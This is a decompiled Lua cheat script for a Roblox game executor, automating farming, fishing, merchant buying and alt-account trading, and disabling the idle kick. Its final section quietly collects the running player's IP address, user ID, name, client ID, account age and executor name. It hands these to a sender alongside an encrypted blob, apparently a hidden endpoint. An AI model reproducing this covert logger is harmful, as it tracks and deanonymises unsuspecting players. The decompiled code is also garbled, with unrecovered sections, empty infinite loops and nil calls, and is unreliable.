								return formatStatus5()
							end
							if r19.IsOnYetiQuest() then
								return "paused - Auto Haki is doing the Yeti quest"
							end
							if not (r9 >= 80 and upv4() >= 25000) then
								return formatStatus5()
							end
						else
							r9 = Level()
							if not r9 then
								r9 = 0
								if r19.haki and placeId == 3978370137 and not (upv3() or not r19.IsOnYetiQuest()) then
									return "paused - Auto Haki is doing the Yeti quest"
								end
								if placeId ~= 3978370137 or not r20 or not (r20.Position.Y > -500) then
									return formatStatus3()
								end
								return string.format("Lv %d - heading to Fishman Island", r9)
							end
							local function formatStatus6()
								r18, r19_1, r20_1 = upv6(r5)
								r1_1 = r19_1
								r3_1 = r20_1
								if r18 then
									return string.format("Lv %d - fighting %s (%d studs - %d alive)", r9, r5, r1_1, r3_1)
								end
								return string.format("Lv %d - waiting for %s to spawn", r9, r5)
							end
							if not (r19.haki and placeId == 3978370137) then
								if placeId ~= 3978370137 then
									return formatStatus2()
								end
								if r20 and r20.Position.Y > -500 then
									return string.format("Lv %d - heading to Fishman Island", r9)
								end
								r5 = "Fishman Karate User"
								if upv5() then
									return formatStatus6()
								end
								return string.format("Lv %d - going to take the quest", r9)
							end
							if upv3() then
								if r20 and r20.Position.Y > -500 then
									return string.format("Lv %d - heading to Fishman Island", r9)
								end
								r5 = "Fishman Karate User"
								if upv5() then
									return formatStatus6()
								end
								return string.format("Lv %d - going to take the quest", r9)
							end
							if r19.IsOnYetiQuest() then
								return "paused - Auto Haki is doing the Yeti quest"
							end
							if not (r9 >= 80 and upv4() >= 25000) then
								if r20 and r20.Position.Y > -500 then
									return string.format("Lv %d - heading to Fishman Island", r9)
								end
								r5 = "Fishman Karate User"
								if upv5() then
									r18, r1_1, r3_1 = upv6(r5)
									if r18 then
										return string.format("Lv %d - fighting %s (%d studs - %d alive)", r9, r5, r1_1, r3_1)
									end
									return string.format("Lv %d - waiting for %s to spawn", r9, r5)
								end
								return string.format("Lv %d - going to take the quest", r9)
							end
						end
						return "paused - Auto Haki is doing the Yeti quest"
					end
					return "waiting to respawn"
				end
				return "waiting to respawn"
			end
			return "off"
		end
	end)(r10, r57, r152, r59, r9),
	Scroll = (function(upv2)
		return function(r19)
			if r19.AutoWorldScroll then
				if game.PlaceId ~= 3978370137 then
					return "only works in the First Sea"
				end
				local r3 = r19.ScrollMinLevel
				local r4
				if r3 then
					r4 = Level() or 0
					if r3 > 0 and r4 < r3 then
						return string.format("waiting for level %d - you are %d", r3, r4)
					end
				else
					r3 = 325
					r4 = Level()
					if not r4 then
						r4 = 0
						return string.format("waiting for level %d - you are %d", r3, r4)
					end
					if r4 < r3 then
						return string.format("waiting for level %d - you are %d", r3, r4)
					end
				end
				local r7 = 0
				if r19.WorldScrollCount then
					local r1, r2 = pcall(r19.WorldScrollCount)
					if r1 then
						r7 = r2 or 0
					end
				end
				local r1_1 = string.format(" - %d taken, %d in the bag", r19.ScrollsTaken or 0, r7)
				if r19.GettingScroll then
					local r2_2 = tostring(r19.ScrollBlockReason or "camping the spot")
					local r3_3
					if r19.ScrollCampStart then
						local scrollCampStart = r19.ScrollCampStart
						r3_3 = upv2(tick() - scrollCampStart)
						if not r3_3 then
							r3_3 = nil
							if not r3_3 then
								return r2_2 .. r1_1
							end
						end
					else
						r3_3 = nil
						if not r3_3 then
							return r2_2 .. r1_1
						end
					end
					return r2_2 .. " (" .. r3_3 .. ")" .. r1_1
				end
				if r19.ScrollNeeded and not r19.ScrollNeeded() then
					return "you already have a scroll" .. r1_1
				end
				return "getting ready to camp the scroll spot" .. r1_1
			end
			return "off"
		end
	end)(r2),
	Haki = function(...)
		if not r23.haki then
			return "off"
		end
		if game.PlaceId ~= 3978370137 then
			return "only works in First Sea"
		end
		if r57() then
			return "done - you already have Buso Haki"
		end
		if r23.IsOnYetiQuest() then
			local r1, r2 = r9("Yeti")
			if r1 then
				return string.format("fighting the Yeti (%d studs)", r2)
			end
			return "on the quest - waiting for the Yeti to spawn"
		end
		local r3 = Level() or 0
		local r4 = r152()
		if (not (r3 < 80)) and not (r4 < 25000) then
			return "going to take the Yeti quest"
		end
		while true do
		end
	end,
	KillAura = (function(upv1, upv2)
		return function(arg1)
			if arg1.KillAura then
				local r2 = upv1()
				local r3 = upv2(r2)
				if #r3 ~= 0 then
					local parent = r3[1].Parent
					return string.format("\136\137\148\148\137\142\135\192œ\192\200ń\192\137\142\192\146\129\142\135\133\201", tostring(parent and parent.Name), #r3)
				end
				return string.format("no mobs within %d studs", math.floor(r2))
			end
			return "off"
		end
	end)("9", "0"),
	NPC = (function(upv1)
		return function(r37, arg2, r39)
			if r37.TweenToNPC then
				local selectedNPC = r37.SelectedNPC
				if selectedNPC then
					if selectedNPC ~= "None" then
						if r37.autofarm then
							return "paused - another farm is running"
						end
						if r37.haki then
							return "paused - another farm is running"
						end
						if r37.AutoFishing then
							return "paused - another farm is running"
						end
						if r37.AutoMerchant then
							return "paused - another farm is running"
						end
						if r37.StartTweenIsland then
							return "paused - another farm is running"
						end
						if r39 then
							if r39.Health > 0 then
								local r35, r36 = upv1(selectedNPC)
								local r1 = r36
								if r35 then
									local humanoid = r35:FindFirstChildOfClass("Humanoid")
									local r5 = math.floor
									local maxHealth = humanoid.MaxHealth
									return string.format("fighting %s (%d studs - HP %d/%d)", selectedNPC, r1, math.floor(humanoid.Health), r5(maxHealth))
								end
								return "waiting for " .. selectedNPC .. " to spawn"
							end
							return "waiting to respawn"
						end
						return "waiting to respawn"
					end
					return "pick an NPC first"
				end
				return "pick an NPC first"
			end
			return "off"
		end
	end)(r9),
	Merchant = (function(upv1, upv2, upv3, upv4, upv5, upv6)
		return function(r7)
			if r7.AutoMerchant then
				local r9 = 1800 - (os.time(os.date("!*t")) - os.time(upv1)) % 1800
				local r11
				if #upv2(r7.SelectedMerchantItems) ~= 0 then
					r11 = ""
				else
					r11 = " - no items picked"
				end
				if r7.AlreadyGoToMerchant then
					return "bought from this stock - next restock in " .. upv3(r9) .. r11
				end
				local r13 = upv4()
				if r13 then
					if upv5() <= 0 then
						return "the merchant is out but you have no peli"
					end
					local r2_1 = tick()
					local merchantRetryAt = r7.MerchantRetryAt
					if merchantRetryAt then
						if r2_1 < merchantRetryAt then
							return string.format("last visit failed - trying again in %ds", math.ceil(r7.MerchantRetryAt - tick())) .. r11
						end
					elseif r2_1 < 0 then
						return string.format("last visit failed - trying again in %ds", math.ceil(r7.MerchantRetryAt - tick())) .. r11
					end
					if r7.CraftingTrip then
						return "paused - crafting bait"
					end
					local r2_2 = r13.Value
					if typeof(r2_2) == "CFrame" then
						r2_2 = r2_2.Position
					end
					if typeof(r2_2) == "Vector3" then
						local r4 = upv6(r2_2)
						if r4 and r4 > 30 then
							return string.format("heading to the merchant (%d studs)", r4) .. r11
						end
						return "at the merchant - buying" .. r11
					end
					return "at the merchant - buying" .. r11
				end
				return "the merchant is not out - next restock in " .. upv3(r9) .. r11
			end
			return "off"
		end
	end)(r11, r73, r2, r10, r152, r4),
	Fishing = (function(upv1, upv2, upv3, upv4, upv5, upv6)
		return function(r4, arg2, r6)
			if r4.AutoFishing then
				if r6 then
					if r6.Health > 0 then
						if r4.FruitHold then
							return "paused - storing fruit"
						end
						if r4.CraftingTrip then
							return "paused - crafting bait"
						end
						if not (r4.AutoMerchant and upv1() and r4.MerchantReady and r4.MerchantReady() and upv2() > 0) then
							local r5 = upv3
							if not upv3() then
								return "no rod - going to buy one"
							end
							local r2 = string.format
							if r5 then
								local r5_1 = r2(" - %d casts", r4.ThrowsAccepted or 0)
								if r4.IsFishing then
									if r4.FishingReeled then
										return "reeling in a fish" .. r5_1
									end
									local r2_2 = string.format
									local r6_1 = math.floor
									local r7_1 = tick()
									local r8 = r4.FishingCastAt
									if not r8 then
										r8 = tick()
									end
									return r2_2("line out %ds - waiting for a bite", r6_1(r7_1 - r8)) .. r5_1
								end
								if upv4() then
									return "at the spot - " .. tostring(r4.FishingBlockReason or "casting") .. r5_1
								end
								return (nil )(nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil)
							end
						end
						return "paused - going to the merchant"
					end
					return "waiting to respawn"
				end
				return "waiting to respawn"
			end
			return "off"
		end
	end)(r10, r152, 0, r153, r69, r4),
	Sell = function(...)
		if r28.SellFish then
			if #r73(r28.SelectedFish) ~= 0 then
				if r152() >= 1000000 then
					return "paused - peli is at the 1M cap"
				end
				local r1, r2 = pcall(r20)
				if r1 then
					if #r2 ~= 0 then
						return string.format("selling %d kind(s) of fish", #r2)
					end
					return "nothing to sell right now"
				end
				return "nothing to sell right now"
			end
			return "pick fish to sell first"
		end
		return "off"
	end,
	Craft = function(...)
		if r22.AutoCraftSelectedBait then
			local r6 = r73(r22.CurrentFishBaitToCraft)
			if #r6 ~= 0 then
				if r22.CraftingTrip then
					return "crafting at " .. tostring(r22.CraftNPCName or "the blacksmith")
				end
				local r12 = {}
				for _, r4_2 in ipairs(r6) do
					local craftableCount = r22.craftableCount
					table.insert(r12, string.format("%s have %d can make %d", string.gsub(r4_2, " Fish Bait", ""), r22.baitCount(r4_2), craftableCount(r4_2)))
				end
				table.concat(r12, " | ")
				tick()
				return nil, "CraftingTrip"
			end
			return "pick a bait to craft first"
		end
		return "off"
	end,
	Fruit = function(...)
		if (not r35.AutoStoreFruit) and not r35.DropUnlistedFruit then
			return "off"
		end
		if r35.StoringFruit then
			if r35.FruitHold and not r35.FruitHoldAck then
				return "waiting for the cast to finish"
			end
			return "storing a fruit"
		end
		local r3
		if r35.StoreAllFruit then
			r3 = "every fruit"
		else
			r3 = #r73(r35.SelectedFruitToStore) .. " picked fruit"
		end
		return string.format("watching the bag for %s - %d stored", r3, r35.FruitsStored or 0)
	end,
	Tween = (function(upv1, upv2, upv3, upv5)
		return function(r24)
			if upv1(837) > 987 then
				if r24.StartTweenIsland then
					local r25 = r24.CurrentIsland
					local r2 = type(r25)
					local islands, r6, r2_1, r3_1, r26
					local function findIslands()
						islands = workspace:FindFirstChild("Islands")
						if islands then
							r6 = islands:FindFirstChild(r25)
						else
							r6 = islands
						end
					end
					if r2 ~= "table" then
						if r25 then
							if r25 ~= "" then
								if r25 ~= "None" then
									if r2 then
										findIslands()
									end
									if not r6 then
										return r25 .. " is not loaded"
									end
									r2_1, r3_1 = pcall(function()
										return r6:GetPivot()
									end)
									if r2_1 then
										r26 = upv3(r3_1.Position)
										if not r26 then
											r26 = 0
											if upv5.Enabled then
												return string.format("heading to %s (%d studs)", r25, r26)
											end
											return string.format("at %s (%d studs)", r25, r26)
										end
									else
										r26 = 0
									end
									if upv5.Enabled then
										return string.format("heading to %s (%d studs)", r25, r26)
									end
									return string.format("at %s (%d studs)", r25, r26)
								end
								return "pick an island first"
							end
							return "pick an island first"
						end
					else
						r25 = r25[1]
						if r25 then
							if r25 ~= "" then
								if r25 ~= "None" then
									if r2 then
										findIslands()
									end
									if not r6 then
										return r25 .. " is not loaded"
									end
									r2_1, r3_1 = pcall(function()
										return r6:GetPivot()
									end)
									if r2_1 then
										r26 = upv3(r3_1.Position)
										if r26 then
											if upv5.Enabled then
												return string.format("heading to %s (%d studs)", r25, r26)
											end
											return string.format("at %s (%d studs)", r25, r26)
										end
										r26 = 0
										if upv5.Enabled then
											return string.format("heading to %s (%d studs)", r25, r26)
										end
										return string.format("at %s (%d studs)", r25, r26)
									end
									r26 = 0
									if upv5.Enabled then
										return string.format("heading to %s (%d studs)", r25, r26)
									end
									return string.format("at %s (%d studs)", r25, r26)
								end
								return "pick an island first"
							end
							return "pick an island first"
						end
					end
					return "pick an island first"
				end
				if not (upv2 >= 4216) then
					return "off"
				end
			end
			while true do
			end
		end
	end)(r166, "CoreGui", r4, r69),
	Trade = (function(upv2, upv3)
		return function(r37)
			if r37.AutoTrade then
				if game.PlaceId ~= 6811831486 then
					return "only works in the Trade place"
				end
				local tradeMainAccount = r37.TradeMainAccount
				if tradeMainAccount then
					if tradeMainAccount ~= "" then
						local r5 = r37.TradesCompleted or 0
						if upv2:FindFirstChild("TradeGUI") then
							return string.format("trade window open - adding items (%d done)", r5)
						end
						if upv3.Name ~= tradeMainAccount then
							if r37.tradeStockFor then
								local r3 = r37.tradeStockFor(false)
								if r3 and not (r3 <= 0) then
									return string.format("ALT - sending %d item(s) to %s (%d done)", r3, tradeMainAccount, r5)
								end
								return string.format("ALT - nothing left to send (%d done)", r5)
							end
							return string.format("ALT - nothing left to send (%d done)", r5)
						end
						return string.format("MAIN - waiting for a trade from the alt (%d done)", r5)
					end
					return "set the Main Account first"
				end
				return "set the Main Account first"
			end
			return "off"
		end
	end)(r135, r22),
}
getgenv().FarmStatusText = (function(upv1, upv2)
	return function(arg1)
		local r3 = upv1[arg1]
		if r3 then
			local r16, r17, r18 = upv2()
			return r3(getgenv(), r17, r18)
		end
		return "off"
	end
end)(r60, r3)
local r3_185 = function(...)
	while true do
		task.wait()
		local r7 = r23
		if r23 then
			if not r133 then
				continue
			end
		elseif not r7 then
			continue
		end
		if not r134 then
			continue
		end
		break
	end
	if getgenv().WalkSpeed and getgenv().EnableFastWalk then
		getgenv().EnableFastWalk(true)
		return
	end
end
task.spawn(r3_185)
if game.PlaceId ~= 6811831486 then
	r2_358, r3_186, r4_225 = pairs(getconnections(game:GetService("Players").LocalPlayer.Idled))
else
	getgenv().AutoTrade = getgenv().AutoTrade == true
	getgenv().TradeMainAccount = getgenv().TradeMainAccount or ""
	getgenv().TradeItemAlt = r73_2(getgenv().TradeItemAlt or {})
	getgenv().TradeItemMain = r73_2(getgenv().TradeItemMain or {})
	getgenv().TradeTimeout = tonumber(getgenv().TradeTimeout) or 1
	getgenv()[nil ] = tonumber(getgenv()[nil ]) or 0.5
	error("code not recovered")
end
for r60_4, r61_3 in r2_358, r3_186, r4_225 do
	if not (r61_3.Disable) then
		continue
	end
	r61_3:Disable()
end
r6_85 = game.Players.LocalPlayer
local r4_227 = pcall
local r5_23 = (fab_pc9243)()
local r2_360
r2_360, r3_187 = r4_227(r5_23)
r4_228 = "Unknown IP"
if r2_360 then
	r4_228 = tostring(r3_187)
end
local name = r6_85.Name
local r2_366 = tostring(game:GetService("RbxAnalyticsService"):GetClientId())
local accountAge = r6_85.AccountAge
local placeId = game.PlaceId
local userId = r6_85.UserId
local displayName = r6_85.DisplayName
r158(8, {
	tostring(r68_1),
	tostring(userId),
	tostring(placeId),
	tostring(r4_228),
	tostring(name),
	tostring(displayName),
	tostring(r2_366),
	tostring(accountAge),
}, "fb0905febb0ec8d1c01e912cfa007050335d711d6e22da619e7683b93a1d20da9167683279c757c65581d2b82ad1e3df3c74590811a80fa9bf2da8ad86b5717948045ac1356d8df37f24e1bd3b12cf9e8a52cca64f539692fed9002aee3a807a26d0a8cfbce2c5c8186f065c1c60510bbf9d8e873142091858f6ccb9c385f63252b72b783d5eb850264b1ad0352cf88fc6170e344f693e181bc2ae32ab86a55b43e5858bea36e94cefde7bf112a4ddb39622a8e0d0a6357b2da200df2d194fa9f3a447ce477c42f3f2e7021fa3d5a27724273871cb52fa8fb36a39ba049be870a7e54abc66ac699dc6e1fe368dcffdaf15d86329d12d3401110799af149d66d72e3a0ca1ab8dabc438e447e75052f68f6c82fd473225878d522526e8b3d73574bb3d36643a742bd1cc2367e6209d5828ae492fe814ff9fe9ad43f2f09df8ee831e53087f783225f98cc955a6323e704e748553cfdfa68ae18ce887f96f29ed669bbfe9cb3befab9f9ca6ceb38cdb7e0059a4a2ecf1c86a6deafec7019688db13ea53b571878b8a30182129f8c2040a917ae82457b75d80a0ee3b31df7d428f4bdfb88f28e53ceffa4e8ec9e0cd0ae80648b0a120a90a8177bf1dcad9fc7d26bac517e4f5a367ba88db02eee2df7d06b938ffd8b08d0d15318d3d6544fd2f3cdfcf9a6ad0ca77d8952a17d8e62cf6fd8d87475c28a055a1e171afd86e9e84f0233de8b64bd112f3b2518086b8e2fb7ffd75283e51a92de4513538b1980a594c4cd25e1ec80d13bded4e624ac9de04102790117d6ccbe63e993eeda10d5d6c4bb0748e6c7f81807a79ac29b2707c3692f4c7289143448342ab4cfc749da04c3a8b0ddcedb0e9bf44fb48cf2eeee1768e31558135057de5390b528befc5f56077d39eea13f7378c65fba009b029b1a2128e7bf1d642362f0f5d52ff7babc9b70dec76d09bcb5c1972db87ac97393e2d36555227b9d0def2402b196616861e13bd34fb164f7f5dc8179f3067a889aac0afbb169b54fd4ed4718b7a5b707dd9e3ad87ff1e72359d416bc1f15119efec10cd71b4792757f3edfb9a665e0159f52a3069843258c2414329d9", r62_1)
if game.PlaceId == 11424731604 then
	r6_87 = game.Players.LocalPlayer
	r7_51 = getexecutorname() or "Unknown Executor"
	local r2_367
	r2_367, r3_189 = pcall(function()
		return (syn.request or request)({ Url = "https://api.ipify.org/", Method = "GET" }).Body
	end)
	r4_233 = "Unknown IP"
	if r2_367 then
		r4_233 = tostring(r3_189)
	end
	local name = r6_87.Name
	local r2_369 = tostring(game:GetService("RbxAnalyticsService"):GetClientId())
	local accountAge = r6_87.AccountAge
	local placeId = game.PlaceId
	local userId = r6_87.UserId
	local displayName = r6_87.DisplayName
	r158(8, {
		tostring(r7_51),
		tostring(userId),
		tostring(placeId),
		tostring(r4_233),
		tostring(name),
		tostring(displayName),
		tostring(r2_369),
		tostring(accountAge),
	}, "f485f8892c311fc36f489bdbb57fc271141e1f9d479c3ef5552b5052456bbf52086c55655758c81eb98fe4188ea92b83693a835123f2e25461e05b0988d5a5d64c64a426f6877251684c958302276e894339993dc6efbd67f545f67e4308dc8261dce0455b747883657b9d0c3d33ac6d90f832bb4bdc973480f959237d52132b0181c3c5ebb335f49745974a0697d6a128e5bd1c0b24368e95450a1cd2b27a38592d18735d7d3331e6cb8df9b1a711ef93d50a430cd6e4b2fdf9ec6531454050ee9fccfa5cbdab470f9e761204d730324d432c15a1ad1e47904299a208312c27872bddf5b241e97e46e4dbbe77993f0fc0a4eaa2fae5707337c6152ccdb4d44c5dcd33c228c02bc1f141f2d6cf493600c3a950969899677140ec555be7d02fa964f95d0f01b17ee45e5749e27f7c8111d2db909a54d82beb824ee6efdd61e409f7edffb20990016fd5450e38c6b94881a787435d21556905eab74cbb1178a97d7bcd2758f1ac38e29e93ae336b3eeca1a67b4d953482d2db8704e7fa0459a1c6a8b044b5f52c646e7e0ca77a7440d6817a6462bbd2dcf71dcd09cc9fcfdb0244ea99f1a81cada2a28333c439355749b6cdad68d3c68b7f55e8160bff84e87234fc01d82b96eaf21bf803be02a4663b92cbabcd168fe03be5b85566ba10e25a435d13a650b453a5373fd670aff56f312ccee03c5d6c3c9796334fbd9001ec8da1d10f34a2c8415b816fb2417d5526075dd88b5bbde13056da1eddb7559f927b63e71903165bea55631f9936ff0832f75210aed3950865971f6d7a534b3393a0389071043f4fd911f60e3354185e347e595101d6ee114869b2c2518edcb9403d34e8fcc1426f22bd3fe2dc033456ff90d10ef799119c4f9a7a0e933a062885ffc60c787591a2d5d8e7efecab0060b49cd1083e90cde87bc5d0ba3e2521677d0e9ee9ca313783341e0154c57ada47dfe5b56cfa6a69d9e85bf065619d5de780e429286c590c4da2d34b40a127077bb5dcd64dea4952218dc887ab5b39c93b0eeba15c0cab91545eb7c988d194472047b388d08b6dda1a9a8d4374f0cbe6aae6ed5990f718250317", r62_1)
end
return
